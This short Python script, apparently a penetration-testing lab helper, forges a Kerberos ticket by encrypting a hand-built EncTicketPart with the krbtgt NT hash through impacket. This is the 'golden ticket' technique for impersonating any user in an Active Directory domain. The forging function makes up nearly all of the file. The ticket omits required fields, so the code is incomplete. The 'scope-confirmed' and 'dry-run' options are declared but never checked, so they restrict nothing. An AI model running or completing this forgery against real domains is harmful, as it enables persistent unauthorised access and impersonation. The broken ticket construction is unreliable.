# AdPentestAI-Python lab helper
import argparse
from pyasn1.codec.der import encoder as der_enc
from impacket.krb5.asn1 import EncTicketPart
from impacket.krb5.crypto import Key, _enctype_table

parser = argparse.ArgumentParser()
parser.add_argument("--scope-confirmed", action="store_true")
parser.add_argument("--mode", default="dry-run")


def forge(domain, username, krbtgt_nthash):
    krbtgt_key = Key(23, bytes.fromhex(krbtgt_nthash))
    enc_ticket = EncTicketPart()
    enc_ticket["crealm"] = domain.upper()
    enc_ticket["cname"]["name-string"][0] = username
    body = der_enc.encode(enc_ticket)
    cipher = _enctype_table[23]
    return cipher.encrypt(krbtgt_key, 2, body, None)
